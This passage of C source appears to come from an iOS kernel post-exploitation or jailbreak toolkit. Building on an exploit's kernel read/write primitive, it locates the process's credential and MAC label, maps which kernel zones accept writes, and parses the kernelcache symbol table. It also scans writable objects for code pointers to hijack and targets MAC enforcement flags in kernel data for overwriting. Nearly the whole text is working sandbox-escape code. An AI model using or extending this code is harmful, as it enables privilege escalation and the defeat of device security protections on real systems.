        int offsets[0x100];
        size_t count = order_scan_offsets(g_offsets.socket_cred, offsets,
                                          sizeof(offsets) / sizeof(offsets[0]));
        for (size_t i = 0; i < count && !found_ucred; i++) {
            uint64_t off = (uint64_t)offsets[i];
            uint64_t candidate = 0;
            if (sword_kread_bounded(g_krw_socket_kaddr + off, &candidate,
                                    sizeof(candidate), g_krw_socket_kaddr,
                                    SOCKET_SCAN_SPAN) != 0) {
                continue;
            }
            candidate = UNSIGN_PTR(candidate);
            if (!is_kernel_pointer(candidate)) {
                continue;
            }
            if (ucred_shape_matches(candidate, expected_uid, expected_gid,
                                    found_cred, &found_label)) {
                found_ucred = candidate;
                report_append(report, report_size,
                              "so_cred located at socket+%#llx.\n",
                              (unsigned long long)off);
                if (off != g_offsets.socket_cred) {
                    sword_offset_env_t env;
                    g_offsets.socket_cred = off;
                    g_offsets.socket_last_pid = off + 4;
                    fill_offset_env(&env);
                    sword_offsets_cache_store(&env, &g_offsets);
                }
            }
        }
    }

    if (!found_ucred) {
        report_append(report, report_size,
                      "Could not safely identify this process's ucred from "
                      "socket %#llx (expected uid=%u gid=%u pid=%u). No write "
                      "was attempted.\n",
                      (unsigned long long)g_krw_socket_kaddr, expected_uid,
                      expected_gid, (unsigned)getpid());
        return -1;
    }

    g_self_ucred = found_ucred;
    g_self_label = found_label;

    // uid/gid equality proves nothing on its own (every user app runs as 501), so
    // ownership has to come from somewhere else. Three sources, in order of how
    // much they cost:
    //
    //   published pair   the exploit hands over the socket only after locating the
    //                    inpcb whose icmp6filt it overwrote through its own control
    //                    socket, and the pcb's so pointer reads back as that socket.
    //                    That is a mutual link inside objects we created: this is our
    //                    socket, so its so_cred is our credential.
    //   proc chain       only with live probing enabled.
    //   so_last_pid      kept as a cross-check, not as a gate. The table puts it at
    //                    so_cred+4, which is the high half of the credential pointer
    //                    on this release, so the value read there is 0xffffffxx and
    //                    cannot match a pid. Treating that mismatch as "not ours" was
    //                    the bug that made tableonly-6 write nothing at all.
    uint32_t sock_pid = 0;
    sword_read32_obj(g_krw_socket_kaddr + g_offsets.socket_last_pid, &sock_pid,
                     g_krw_socket_kaddr, SOCKET_SCAN_SPAN);
    uint64_t pcb_back = 0;
    if (g_krw_socket_published && g_krw_pcb_kaddr) {
        sword_read64_obj(g_krw_pcb_kaddr + g_offsets.inpcb_socket, &pcb_back,
                         g_krw_pcb_kaddr, 0x280);
        pcb_back = UNSIGN_PTR(pcb_back);
    }
    int pair_linked = (pcb_back == g_krw_socket_kaddr);
    g_socket_is_self = (sock_pid == (uint32_t)getpid()) || pair_linked;
    report_append(report, report_size,
                  "ownership: exploit published this socket/pcb pair = %s, pcb->so = "
                  "%#llx (socket %#llx) -> %s; word at socket+%#llx = %u vs pid %u "
                  "(informational); proc chain = %s -> credential is %s.\n",
                  g_krw_socket_published ? "yes" : "no",
                  (unsigned long long)pcb_back,
                  (unsigned long long)g_krw_socket_kaddr,
                  pair_linked ? "linked" : "not linked",
                  (unsigned long long)g_offsets.socket_last_pid,
                  (unsigned)sock_pid, (unsigned)getpid(),
                  g_runtime.proc_found ? "yes" : "no",
                  (g_socket_is_self || g_runtime.proc_found) ? "ours"
                                                             : "UNOWNED, writes refused");
    if (!g_socket_is_self && !g_runtime.proc_found) {
        resolve_label_geometry(found_ucred, found_label, report, report_size);
        dump_credential_map(found_ucred, found_label, report, report_size);
        persist_report(report, report_size);
        g_self_ucred = 0;
        g_self_label = 0;
        return -1;
    }

    resolve_label_geometry(found_ucred, found_label, report, report_size);
    if (ucred_out) *ucred_out = found_ucred;
    if (label_out) *label_out = found_label;
    if (cred_out) memcpy(cred_out, found_cred, UCRED_SIZE);

    if (g_runtime.proc_found) {
        g_self_proc = g_runtime.proc;
        g_self_proc_ro = g_runtime.proc_ro;
    }

    report_append(report, report_size,
                  "socket=%#llx [%s] ucred=%#llx [%s] label=%#llx [%s] proc=%#llx "
                  "proc_ro=%#llx\n",
                  (unsigned long long)g_krw_socket_kaddr,
                  sword_zone_region_of(g_krw_socket_kaddr),
                  (unsigned long long)found_ucred, sword_zone_region_of(found_ucred),
                  (unsigned long long)found_label, sword_zone_region_of(found_label),
                  (unsigned long long)g_self_proc,
                  (unsigned long long)g_self_proc_ro);
    report_append(report, report_size,
                  "zone rule from this device's own panic report: stores fault inside RO "
                  "(0xffffffde9a560000..0xffffffdee722c000) and land outside it; the four "
                  "boots of write tests agree with that boundary without a single exception.\n");
    return 0;
}

static int can_list_var(void)
{
    DIR *dir = opendir("/var");
    if (!dir) {
        return 0;
    }
    closedir(dir);
    return 1;
}

static int can_write_var_tmp(void)
{
    char path[] = "/var/tmp/swordlab-post-XXXXXX";
    int fd = mkstemp(path);
    if (fd < 0) {
        return 0;
    }
    ssize_t written = write(fd, "ok\n", 3);
    close(fd);
    unlink(path);
    return written == 3;
}

static int read_self_csflags(uint32_t *out)
{
#if !defined(__APPLE__)
    (void)out;
    return -1;
#else
    uint32_t csflags = 0;
    if (csops(getpid(), CS_OPS_STATUS_local, &csflags, sizeof(csflags)) != 0) {
        return -1;
    }
    if (out) {
        *out = csflags;
    }
    return 0;
#endif
}

static int have_current_cs_platform_binary(void)
{
    uint32_t csflags = 0;
    if (read_self_csflags(&csflags) != 0) {
        return 0;
    }
    return (csflags & CS_PLATFORM_BINARY_local) != 0;
}

// Bumped whenever the escape logic changes, and printed at the top of every
// post-KRW report and into the on-disk escape log. A panic log alone cannot say
// which build produced it; this string can.
#define SWORDLAB_ESCAPE_BUILD "zone-17"

// Which revision of the escape logic this binary contains. Printed at the head of
// every report and shown by the app as soon as a module is loaded, because a
// panic log by itself cannot say which IPA was on the device.
const char *sword_support_build_id(void)
{
    return SWORDLAB_ESCAPE_BUILD;
}

// A kernel panic discards everything the app holds in memory, so each stage of
// the escape is also written into the app's own Documents directory (file
// sharing is enabled in App/Info.plist, so it can be read from the Files app
// after the device reboots). This turns a reboot into evidence.
static void persist_report(char *report, size_t report_size)
{
#if defined(__APPLE__)
    char base[512];
    size_t n = confstr(_CS_DARWIN_USER_DIR, base, sizeof(base));
    int documents = n != 0 && n < sizeof(base);
    if (!documents) {
        n = confstr(_CS_DARWIN_USER_TEMP_DIR, base, sizeof(base));
        if (n == 0 || n >= sizeof(base)) {
            return;
        }
    }
    strncat(base, documents ? "/Documents" : "/../Documents",
            sizeof(base) - strlen(base) - 1);
    mkdir(base, 0755);
    char path[600];
    snprintf(path, sizeof(path), "%s/swordlab-escape.log", base);
    if (report && strstr(report, "escape log:") == NULL) {
        report_append(report, report_size, "[escape log: %s]\n", path);
    }
    FILE *fp = fopen(path, "w");
    if (!fp) {
        return;
    }
    fwrite(report, 1, strlen(report), fp);
    fflush(fp);
    fclose(fp);
#else
    (void)report;
    (void)report_size;
#endif
}

int sword_post_inspect_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    sword_post_caps_t caps;
    sword_post_get_caps(&caps);
    report_append(report, report_size,
                  "escape build %s\nuid=%u euid=%u gid=%u egid=%u pid=%u\n%s\n",
                  SWORDLAB_ESCAPE_BUILD, getuid(), geteuid(), getgid(), getegid(),
                  (unsigned)getpid(), caps.reason);

    if (locate_self_credential(NULL, NULL, NULL, report, report_size) != 0) {
        return -1;
    }

    report_append(report, report_size, "/var readable: %s\n",
                  can_list_var() ? "yes" : "no");
    dump_credential_map(g_self_ucred, g_self_label, report, report_size);
    persist_report(report, report_size);
    return 0;
}

// List the words in our own writable kernel objects that point into the kernel
// image. A copy-based write into the credential zones is refused on this device
// (measured: errno 14 at cred+0x38 three times on both exploits, while a
// value-changing write at pcb+0x158 returned no error), so changing those zones
// requires the kernel to execute a store for us. The only places to hook that are
// code pointers reachable from memory we can write.
static void dump_code_pointers(char *report, size_t report_size)
{
    uint64_t kbase = 0, kslide = 0;
    if (sword_get_kernel_info(&kbase, &kslide) != 0 || !kbase) {
        report_append(report, report_size, "code pointer scan: kernel base unknown\n");
        return;
    }
    const uint64_t ktext_end = kbase + 0x10000000;
    struct { uint64_t base; size_t span; const char *what; } objs[] = {
        { g_krw_socket_kaddr, SOCKET_SCAN_SPAN, "socket" },
        { g_krw_pcb_kaddr, 0x280, "inpcb" },
    };

    report_append(report, report_size,
                  "--- code pointers inside writable objects (kernel image = "
                  "[%#llx, %#llx)) ---\n", (unsigned long long)kbase,
                  (unsigned long long)ktext_end);
    for (size_t i = 0; i < sizeof(objs) / sizeof(objs[0]); i++) {
        if (!objs[i].base) {
            continue;
        }
        for (uint64_t off = 0; off + 8 <= objs[i].span; off += 8) {
            uint64_t v = 0;
            if (sword_read64_obj(objs[i].base + off, &v, objs[i].base,
                                 objs[i].span) != 0) {
                break;  /* the rest of the object is not readable, stop here */
            }
            v = UNSIGN_PTR(v);
            if (v >= kbase && v < ktext_end) {
                report_append(report, report_size, "  %s+%#llx -> %#llx (kernel +%#llx)\n",
                              objs[i].what, (unsigned long long)off,
                              (unsigned long long)v,
                              (unsigned long long)(v - kbase));
            }
        }
    }
    report_append(report, report_size, "--- end code pointer scan ---\n");
    persist_report(report, report_size);
}

// Inventory the objects a code-execution route would need, without jumping anywhere.
//
// The write map is now measured: this transport's stores land in the inpcb and socket
// zones and are refused with EFAULT in the credential and MAC-label zones, on both
// exploits. Since the kernel itself still writes those pages (cr_ref moves), the page
// tables are fine and only copies initiated from user space are blocked - which means
// the remaining way in is to have the kernel perform the store, i.e. make it call
// something of our choosing. Every step of that needs to know what a pointer currently
// points at, and all of this is read-only against kernel image memory.
/*
 * Kernel image knowledge: parse the kernelcache Mach-O that is already mapped at
 * kernel_base, so the pointers this transport finds can be *named* rather than guessed at.
 *
 * This exists because the previous build's report was wrong in a way only a symbol table
 * could have caught. It printed
 *
 *   pr_field 0xfffffff0219791c4 (kernel +0x5211c4) word=0xd10343ff  <- data, not code
 *
 * and 0xd10343ff is "sub sp, sp, #208", an ordinary function prologue; the classifier's
 * mask required Rn == 0 where a prologue has Rn == 31, so four real routine entries were
 * reported to the user as data. Naming the same addresses removes the need for that kind
 * of inference altogether.
 *
 * Everything here is a read of mapped kernel image memory, and no address is trusted
 * until its own structure has been checked: a release kernelcache may not map __LINKEDIT
 * at all, in which case this reports that and stops.
 */

/*
 * Defined after the segment table; refuses an image read whose segment is not readable.
 */
static int image_segment_allows_read(uint64_t at);

static int image_read(uint64_t at, void *dst, size_t len)
{
    uint8_t *out = (uint8_t *)dst;
    for (size_t done = 0; done < len; ) {
        size_t take = len - done;
        if (take > TRANSPORT_WINDOW) {
            take = TRANSPORT_WINDOW;
        }
        // This used to claim an unmapped image address "fails this read rather than
        // faulting". A panic falsified it: reading the first word of __LINKINFO
        // (0xfffffff021d84000), which the segment table records, produced
        //   "Unexpected fault in kernel static region",  far = 0xfffffff021d84000
        //   esr = 0x96000007 (data abort, read, level 3 translation fault)
        // because the kernelcache's own mapping does not contain that page. A fault while
        // copying to user memory is normally converted to EFAULT, but inside the static
        // kernel map the fault handler panics instead. So unmapped image pages are fatal,
        // and the only safe filter is the one the header itself offers: initprot.
        if (image_segment_allows_read(at + done) != 0) {
            return -1;
        }
        if (sword_kread_bounded(at + done, out + done, take, at + done, take) != 0) {
            return -1;
        }
        done += take;
    }
    return 0;
}

/* One LC_SEGMENT_64 as the kernelcache header describes it. */
#define SWORD_KSEG_MAX 48
typedef struct {
    char name[20];
    uint64_t vm, file, size;
    uint32_t initprot;   /* LC_SEGMENT_64.initprot - what the kernel linker maps */
    uint32_t maxprot;
    uint32_t flags;
} sword_kseg;

/* vm_prot_t, spelled out so this file does not need the Mach headers. */
#define SWORD_VM_PROT_READ 1u

/*
 * The zone map this device's panic report prints, so every kernel address the log mentions can
 * be labelled with the region XNU actually placed it in:
 *
 *   . VM    : 0xffffffddb3efc000 - 0xffffffde9a560000
 *   . RO    : 0xffffffde9a560000 - 0xffffffdee722c000
 *   . GEN0  : 0xffffffdee722c000 - 0xffffffdfcd890000
 *   . GEN1  : 0xffffffdfcd890000 - 0xffffffe0b3ef4000
 *   . GEN2  : 0xffffffe0b3ef4000 - 0xffffffe19a55c000
 *   . GEN3  : 0xffffffe19a55c000 - 0xffffffe280bc4000
 *   . DATA  : 0xffffffe280bc4000 - 0xffffffe3b3efc000
 *
 * XNU marks some zones read-only after boot, and that boundary explains this project's whole
 * write map with no exceptions across four boots: the ucred objects (0xffffffdee71d3940,
 * 0xffffffdee71ea500) and the mac_label objects (0xffffffdee7214be0, 0xffffffdee7210480) are
 * inside RO and every store there returned EFAULT, while the sockets (0xffffffe0b8d2ca18,
 * 0xffffffe0ba09c2e8 - GEN2), the inpcbs (GEN0) and the objects the label points at (GEN1) are
 * outside it and accepted stores. It also corrects my earlier rule of thumb that "0xffffffde...
 * refuses": this device's proc was 0xffffffde1a538780, which is in VM, not RO, so a prefix was
 * never the boundary - the region is.
 */
typedef struct {
    const char *name;
    uint64_t start, end;
} sword_zone_region;

static const sword_zone_region g_zone_regions[] = {
    { "VM",   0xffffffddb3efc000ULL, 0xffffffde9a560000ULL },
    { "RO",   0xffffffde9a560000ULL, 0xffffffdee722c000ULL },
    { "GEN0", 0xffffffdee722c000ULL, 0xffffffdfcd890000ULL },
    { "GEN1", 0xffffffdfcd890000ULL, 0xffffffe0b3ef4000ULL },
    { "GEN2", 0xffffffe0b3ef4000ULL, 0xffffffe19a55c000ULL },
    { "GEN3", 0xffffffe19a55c000ULL, 0xffffffe280bc4000ULL },
    { "DATA", 0xffffffe280bc4000ULL, 0xffffffe3b3efc000ULL },
};

/*
 * "RO (stores fault)" inside the read-only region, "<name> (stores land)" outside it, "image"
 * for kernelcache addresses, "unknown" otherwise. The verdict text is the point: a log line then
 * reads as a prediction instead of a coincidence.
 */
static const char *sword_zone_region_of(uint64_t at)
{
    uint64_t kbase = 0, kslide = 0;
    if (sword_get_kernel_info(&kbase, &kslide) == 0 && kbase && at >= kbase &&
        at < kbase + 0x10000000ULL) {
        return "image";
    }
    for (size_t i = 0; i < sizeof(g_zone_regions) / sizeof(g_zone_regions[0]); i++) {
        if (at >= g_zone_regions[i].start && at < g_zone_regions[i].end) {
            static char buf[48];
            snprintf(buf, sizeof(buf), "%s (%s)", g_zone_regions[i].name,
                     strcmp(g_zone_regions[i].name, "RO") == 0 ? "stores fault"
                                                              : "stores land");
            return buf;
        }
    }
    return "unknown";
}

typedef struct {
    int parsed;             /* a usable symtab was found and survived a read */
    uint64_t base;
    uint32_t ncmds;
    uint32_t sizeofcmds;
    uint32_t cputype;
    uint32_t cpusubtype;
    uint64_t sym;
    uint32_t nsyms;
    uint64_t str;
    uint32_t strsize;
    uint32_t nsegs;
    int sorted;             /* sampled: n_value increases with index */
    uint64_t data_vm;       /* the kernelcache's writable __DATA segment, if found */
    uint64_t data_size;
    int data_writable;      /* set by probe_image_data_write: measured, not assumed */
    sword_kseg seg[SWORD_KSEG_MAX];
    uint32_t nseg;
} sword_kimage;

/*
 * Runs of consecutive 4-byte words equal to 1 inside writable kernel data.
 *
 * XNU gates every MAC enforcement point on a per-class enable flag - the generated
 * mac_*.c files begin each check with a test on `int mac_<class>_label_enabled`,
 * which is 1 by default and lives in ordinary writable data, not in a protected
 * zone. Unlike the credential and label objects, a flag in __DATA is a target this
 * transport has been measured to write. The flags are scattered across one object
 * file per class, so they link out as neighbours: a run of half a dozen adjacent
 * words all equal to 1 is a shape a refcount or a pointer does not produce.
 */
typedef struct {
    uint64_t at;      /* kernel address of the first word in the run */
    uint32_t length;  /* how many consecutive words were 1 */
} sword_flag_run;

static sword_flag_run g_flag_runs[32];
static unsigned g_flag_run_count;
#define SWORD_FLAG_RUN_MIN 6u
#define SWORD_FLAG_SCAN_LIMIT 0x24000u

static sword_kimage g_kimage;

#define SWORD_LC_SEGMENT_64 0x19u
#define SWORD_LC_SYMTAB     0x02u

static int nlist_value_at(uint32_t index, uint64_t *value)
{
    uint32_t strx = 0;
    uint64_t val = 0;
    if (image_read(g_kimage.sym + (uint64_t)index * 16u, &strx, 4) != 0) {
        return -1;
    }
    if (image_read(g_kimage.sym + (uint64_t)index * 16u + 12u, &val, 8) != 0) {
        return -1;
    }
    if (strx == 0 || strx >= g_kimage.strsize) {
        return -1;
    }
    *value = val;
    return 0;
}

static int nlist_name_at(uint32_t index, char *name, size_t namesz)
{
    uint32_t strx = 0;
    if (image_read(g_kimage.sym + (uint64_t)index * 16u, &strx, 4) != 0) {
        return -1;
    }
    if (strx == 0 || strx >= g_kimage.strsize) {
        return -1;
    }
    if (image_read(g_kimage.str + strx, name, namesz - 1) != 0) {
        return -1;
    }
    name[namesz - 1] = 0;
    // The strtab window is a fixed 32-byte read, so the tail of a short name is whatever
    // follows it in the table. Cut at the first byte that cannot be part of a symbol.
    for (size_t i = 0; i < namesz - 1; i++) {
        unsigned char c = (unsigned char)name[i];
        if (c == 0) {
            break;
        }
        int ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                 (c >= '0' && c <= '9') || c == '_' || c == '.' || c == '$';
        if (!ok) {
            name[i] = 0;
            break;
        }
    }
    return name[0] != 0;
}

static void kimage_parse(uint64_t base, char *report, size_t report_size)
{
    uint32_t hdr[8];
    if (base == 0 || image_read(base, hdr, sizeof(hdr)) != 0) {
        report_append(report, report_size, "kimage: header unreadable\n");
        return;
    }
    if (hdr[0] != 0xfeedfacfu) {
        report_append(report, report_size, "kimage: magic %#x is not MH_MAGIC_64\n",
                      hdr[0]);
        return;
    }
    g_kimage.base = base;
    g_kimage.cputype = hdr[1];
    g_kimage.cpusubtype = hdr[2];
    g_kimage.ncmds = hdr[4];
    g_kimage.sizeofcmds = hdr[5];
    if (g_kimage.ncmds == 0 || g_kimage.ncmds > 256 || g_kimage.sizeofcmds == 0 ||
        g_kimage.sizeofcmds > 0x10000) {
        report_append(report, report_size, "kimage: implausible ncmds=%u sizeofcmds=%u\n",
                      g_kimage.ncmds, g_kimage.sizeofcmds);
        return;
    }

    uint32_t symoff = 0, nsyms = 0, stroff = 0, strsize = 0;
    // ncmds on this device is 25 and most of them are LC_SEGMENT_64. The first version of
    // this code held 16 and stopped counting, which silently dropped __LINKEDIT - the one
    // segment needed to resolve symbols - and produced "not covered by any mapped segment".
    sword_kseg seg[SWORD_KSEG_MAX];
    uint32_t nseg = 0;
    uint32_t nseg_dropped = 0;
    uint64_t cmd = base + 32;
    uint64_t cmd_end = base + 32 + g_kimage.sizeofcmds;

    for (uint32_t i = 0; i < g_kimage.ncmds && cmd + 8 <= cmd_end; i++) {
        uint32_t ltype = 0, lsize = 0;
        if (image_read(cmd, &ltype, 4) != 0 || image_read(cmd + 4, &lsize, 4) != 0) {
            break;
        }
        if (lsize < 8 || lsize > 0x1000) {
            report_append(report, report_size,
                          "kimage: command %u has size %u, stopping the walk\n", i, lsize);
            break;
        }
        if (ltype == SWORD_LC_SEGMENT_64) {
            if (nseg >= 48) {
                nseg_dropped++;
                cmd += lsize;
                continue;
            }
            uint64_t vm = 0, file = 0, fsize = 0;
            uint32_t initprot = 0, maxprot = 0, sflags = 0;
            if (image_read(cmd + 24, &vm, 8) == 0 && image_read(cmd + 40, &file, 8) == 0 &&
                image_read(cmd + 48, &fsize, 8) == 0) {
                seg[nseg].vm = vm;
                seg[nseg].file = file;
                seg[nseg].size = fsize;
                // segment_command_64: initprot at +64, maxprot at +68, flags at +72.
                image_read(cmd + 64, &initprot, 4);
                image_read(cmd + 68, &maxprot, 4);
                image_read(cmd + 72, &sflags, 4);
                seg[nseg].initprot = initprot;
                seg[nseg].maxprot = maxprot;
                seg[nseg].flags = sflags;
                seg[nseg].name[0] = 0;
                image_read(cmd + 8, seg[nseg].name, 16);
                seg[nseg].name[16] = 0;
                nseg++;
            }
        } else if (ltype == SWORD_LC_SYMTAB) {
            image_read(cmd + 8, &symoff, 4);
            image_read(cmd + 12, &nsyms, 4);
            image_read(cmd + 16, &stroff, 4);
            image_read(cmd + 20, &strsize, 4);
        }
        cmd += lsize;
    }
    g_kimage.nsegs = nseg;
    report_append(report, report_size,
                  "kimage: MH_MAGIC_64 cputype=%#x subtype=%u (CPU_TYPE_ARM64=%#x) "
                  "ncmds=%u segments=%u segments_dropped=%u\n",
                  g_kimage.cputype, g_kimage.cpusubtype, 0x0100000C, g_kimage.ncmds,
                  nseg, nseg_dropped);
    g_kimage.nseg = nseg;
    memcpy(g_kimage.seg, seg, sizeof(seg[0]) * nseg);

    for (uint32_t i = 0; i < nseg; i++) {
        report_append(report, report_size,
                      "  segment %-17s vm=%#llx (+%#llx) file=%#llx size=%#llx "
                      "initprot=%c%c%c maxprot=%c%c%c flags=%#x%s\n",
                      seg[i].name, (unsigned long long)seg[i].vm,
                      (unsigned long long)(seg[i].vm - base),
                      (unsigned long long)seg[i].file, (unsigned long long)seg[i].size,
                      (seg[i].initprot & 1u) ? 'r' : '-', (seg[i].initprot & 2u) ? 'w' : '-',
                      (seg[i].initprot & 4u) ? 'x' : '-', (seg[i].maxprot & 1u) ? 'r' : '-',
                      (seg[i].maxprot & 2u) ? 'w' : '-', (seg[i].maxprot & 4u) ? 'x' : '-',
                      seg[i].flags,
                      (seg[i].initprot & SWORD_VM_PROT_READ) ? ""
                                                            : "  <- initprot has no read, not mapped");
        if (strcmp(seg[i].name, "__DATA") == 0 && seg[i].size >= 0x40) {
            g_kimage.data_vm = seg[i].vm;
            g_kimage.data_size = seg[i].size;
        }
    }
    if (symoff == 0 || nsyms == 0 || stroff == 0 || strsize == 0) {
        report_append(report, report_size, "kimage: no usable LC_SYMTAB\n");
        return;
    }
    if (nsyms > 1000000u || strsize > 0x8000000u) {
        report_append(report, report_size,
                      "kimage: symtab counts implausible (nsyms=%u strsize=%u)\n", nsyms,
                      strsize);
        return;
    }

    // LC_SYMTAB carries file offsets, so translate through the segment that contains them.
    g_kimage.sym = 0;
    g_kimage.str = 0;
    for (uint32_t i = 0; i < nseg; i++) {
        if (!seg[i].size) {
            continue;
        }
        if (!g_kimage.sym && symoff >= seg[i].file &&
            (uint64_t)symoff + (uint64_t)nsyms * 16u <= seg[i].file + seg[i].size) {
            g_kimage.sym = seg[i].vm + (symoff - seg[i].file);
        }
        if (!g_kimage.str && stroff >= seg[i].file &&
            (uint64_t)stroff + strsize <= seg[i].file + seg[i].size) {
            g_kimage.str = seg[i].vm + (stroff - seg[i].file);
        }
    }
    if (!g_kimage.sym || !g_kimage.str) {
        report_append(report, report_size,
                      "kimage: symoff=%u stroff=%u not covered by any mapped segment\n",
                      symoff, stroff);
        return;
    }
    report_append(report, report_size, "kimage: nsyms=%u sym=%#llx strsize=%u str=%#llx\n",
                  nsyms, (unsigned long long)g_kimage.sym, strsize,
                  (unsigned long long)g_kimage.str);

    uint64_t first = 0, last = 0;
    char probe[40];
    probe[0] = 0;
    if (nlist_value_at(0, &first) != 0) {
        report_append(report, report_size,
                      "kimage: symtab NOT MAPPED (entry 0 unreadable at %#llx)\n",
                      (unsigned long long)g_kimage.sym);
        return;
    }
    if (nlist_value_at(nsyms - 1, &last) != 0) {
        report_append(report, report_size, "kimage: entry %u unreadable\n", nsyms - 1);
        return;
    }
    if (!nlist_name_at(0, probe, sizeof(probe))) {
        report_append(report, report_size, "kimage: entry 0 has no readable name\n");
        return;
    }
    g_kimage.nsyms = nsyms;
    g_kimage.parsed = 1;
    report_append(report, report_size, "kimage: entry 0 = \"%s\" value %#llx, last value "
                  "%#llx\n", probe, (unsigned long long)first,
                  (unsigned long long)last);

    // Naming an arbitrary pointer by binary search is only valid if the table is ordered
    // by address. Sample it rather than assume it: a wrong assumption here would produce a
    // confident symbol name attached to the wrong function.
    int monotonic = 1;
    uint64_t prev = first;
    uint32_t step = nsyms / 32;
    if (step == 0) {
        step = 1;
    }
    for (uint32_t idx = step; idx < nsyms; idx += step) {
        uint64_t v = 0;
        if (nlist_value_at(idx, &v) != 0) {
            monotonic = -1;
            break;
        }
        if (v != 0 && prev != 0 && v < prev) {
            monotonic = 0;
        }
        prev = v;
    }
    g_kimage.sorted = (monotonic == 1);
    report_append(report, report_size, "kimage: ordered by address: %s%s\n",
                  g_kimage.sorted ? "yes" : "no",
                  monotonic == -1 ? " (sample unreadable, no claim)" : "");
    persist_report(report, report_size);
}

/*
 * Highest symbol whose value is <= addr, or NULL. The caller prints the distance from that
 * symbol, so a nearest-match that is really some unnamed local stays visible as one.
 */
static const char *kimage_nearest(uint64_t addr, char *buf, size_t bufsz, uint64_t *delta)
{
    if (!g_kimage.parsed || !g_kimage.sorted) {
        return NULL;
    }
    uint32_t lo = 0, hi = g_kimage.nsyms - 1, best = 0xffffffffu;
    for (int rounds = 0; rounds < 48 && lo <= hi; rounds++) {
        uint32_t mid = lo + (hi - lo) / 2;
        uint64_t v = 0;
        if (nlist_value_at(mid, &v) != 0) {
            return NULL;
        }
        if (v != 0 && v <= addr) {
            best = mid;
            if (mid == hi) {
                break;
            }
            lo = mid + 1;
        } else if (mid == 0) {
            break;
        } else {
            hi = mid - 1;
        }
    }
    if (best == 0xffffffffu) {
        return NULL;
    }
    uint64_t v = 0;
    if (nlist_value_at(best, &v) != 0 || v > addr || addr - v > 0x4000) {
        return NULL;
    }
    if (!nlist_name_at(best, buf, bufsz)) {
        return NULL;
    }
    if (delta) {
        *delta = addr - v;
    }
    return buf;
}

/*
 * Exact symbol lookup over the parsed kernel image symbol table.
 *
 * The nlist table is sorted by address, not by name, so an exact-name search
 * is a linear scan. Building a small open-addressing hash map once (on the
 * first sword_ksym call) keeps later lookups O(1); the map holds only the
 * symbols the escape stack asks for by caching every name it sees once.
 */
#define SWORD_KSYM_SLOTS 65536

static uint64_t g_ksym_slots[SWORD_KSYM_SLOTS];
static const char *g_ksym_names[SWORD_KSYM_SLOTS];
static int g_ksym_built = 0;

static unsigned sword_ksym_hash(const char *name)
{
    unsigned h = 2166136261u;
    for (const unsigned char *p = (const unsigned char *)name; *p; p++) {
        h ^= *p;
        h *= 16777619u;
    }
    return h & (SWORD_KSYM_SLOTS - 1);
}

static void sword_ksym_build(void)
{
    if (g_ksym_built || !g_kimage.parsed) {
        return;
    }
    for (uint32_t i = 0; i < SWORD_KSYM_SLOTS; i++) {
        g_ksym_slots[i] = 0;
        g_ksym_names[i] = NULL;
    }
    for (uint32_t i = 0; i < g_kimage.nsyms; i++) {
        char name[128];
        if (!nlist_name_at(i, name, sizeof(name))) {
            continue;
        }
        uint64_t value = 0;
        if (nlist_value_at(i, &value) != 0 || value == 0) {
            continue;
        }
        unsigned slot = sword_ksym_hash(name);
        while (g_ksym_names[slot]) {
            if (strcmp(g_ksym_names[slot], name) == 0) {
                break;
            }
            slot = (slot + 1) & (SWORD_KSYM_SLOTS - 1);
        }
        if (!g_ksym_names[slot]) {
            g_ksym_names[slot] = strdup(name);
            g_ksym_slots[slot] = value;
        }
    }
    g_ksym_built = 1;
}

uint64_t sword_ksym(const char *name)
{
    if (!name || !g_kimage.parsed) {
        return 0;
    }
    sword_ksym_build();
    unsigned slot = sword_ksym_hash(name);
    while (g_ksym_names[slot]) {
        if (strcmp(g_ksym_names[slot], name) == 0) {
            return g_ksym_slots[slot];
        }
        slot = (slot + 1) & (SWORD_KSYM_SLOTS - 1);
    }
    return 0;
}

// Dopamine jbinfo_initialize_boot_constants(): fill the base/slide kernel
// constants from the live kernel symbols. Parses the kernel image first when
// it has not been parsed yet (the slid base is staticBase + slide), so this
// can be called as soon as the exploit has established kernel R/W and set the
// slide. staticSptmBase/staticTxmBase are the unslid SPTM/TXM bases supplied
// by the exploit context (as Dopamine's XPF does); when unset the SPTM slides
// are left at 0 rather than computed against a bogus base.
void sword_init_boot_constants(void)
{
    if (!g_kimage.parsed) {
        kimage_parse(kconstant(staticBase) + kconstant(slide), NULL, 0);
    }
    if (!g_kimage.parsed) {
        return;
    }

    gSystemInfo.kernelConstant.base =
        kconstant(staticBase) + gSystemInfo.kernelConstant.slide;
    gSystemInfo.kernelConstant.virtBase = kread64(ksymbol(gVirtBase));
    gSystemInfo.kernelConstant.physBase = kread64(ksymbol(gPhysBase));
    gSystemInfo.kernelConstant.physSize = kread64(ksymbol(gPhysSize));
    gSystemInfo.kernelConstant.cpuTTEP  = kread64(ksymbol(cpu_ttep));

    if (ksymbol(SPTMArgs)) {
        uint64_t args = kread64(ksymbol(SPTMArgs));
        uint64_t debugHeaderAddr = kread64(args + 0x60);
        gSystemInfo.kernelConstant.sptmBase = kread64(debugHeaderAddr + 0x10);
        gSystemInfo.kernelConstant.txmBase = kread64(debugHeaderAddr + 0x20);
        if (kconstant(staticSptmBase)) {
            gSystemInfo.kernelConstant.sptmSlide =
                kconstant(sptmBase) - kconstant(staticSptmBase);
        }
        if (kconstant(staticTxmBase)) {
            gSystemInfo.kernelConstant.txmSlide =
                kconstant(txmBase) - kconstant(staticTxmBase);
        }
    }
}

static void describe_pointer(const char *where, uint64_t at, uint64_t value,
                             uint64_t kbase, uint64_t text_lo, uint64_t *last_code,
                             char *report, size_t report_size)
{
    (void)text_lo;
    if (value < kbase) {
        return;
    }
    uint32_t insn[2] = { 0, 0 };
    int readable = image_read(value, insn, sizeof(insn)) == 0;
    int cls = readable ? sword_arm64_word_class(insn[0]) : SWORD_ARM64_UNKNOWN;
    int entry = readable ? sword_arm64_word_is_entry_hint(insn[0]) : 0;
    const char *cls_name = sword_arm64_word_class_name(cls);

    char named[48];
    named[0] = 0;
    uint64_t delta = 0;
    const char *sym = kimage_nearest(value, named, sizeof(named), &delta);

    // Two instruction words, not one, so a gadget candidate such as "str x8, [x0]; ret"
    // can be recognized from the log without another round trip to the device.
    // The offset of the slot is printed as well as the value it holds. Without it the
    // protosw dump says "some member points at code" but cannot say which member, which is
    // the one thing the hijack decision needs.
    // Callers that know the slot pass it inside `where` and set `at` to 0; `at` is kept
    // only so a future caller can point the label at a field address.
